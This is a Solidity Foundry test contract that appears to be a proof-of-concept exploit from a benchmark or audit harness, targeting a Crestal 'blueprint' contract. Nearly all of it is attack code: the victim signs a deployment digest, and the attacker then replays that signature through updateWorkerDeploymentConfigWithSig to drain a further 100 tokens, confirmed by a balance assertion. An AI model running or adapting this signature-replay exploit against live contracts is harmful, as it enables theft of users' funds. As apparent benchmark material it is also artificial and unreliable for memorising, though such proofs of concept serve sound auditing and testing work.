// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_420_L07_r1 is ExhibitHarness {
    uint256 constant VICTIM_PK = 0xA11CE;
    address constant ATTACKER = address(0xBEEF);

    function exploit() internal override {
        address victim = vm.addr(VICTIM_PK);
        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setup(victim);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "base64proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _sign(pid, proposal, url);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithTokenWithSig(
            pid, proposal, dummyAddress, url, address(mockToken), sig
        );

        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        uint256 beforeBal = mockToken.balanceOf(victim);
        vm.prank(ATTACKER);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, proposal, sig
        );
        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim not charged");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }
}
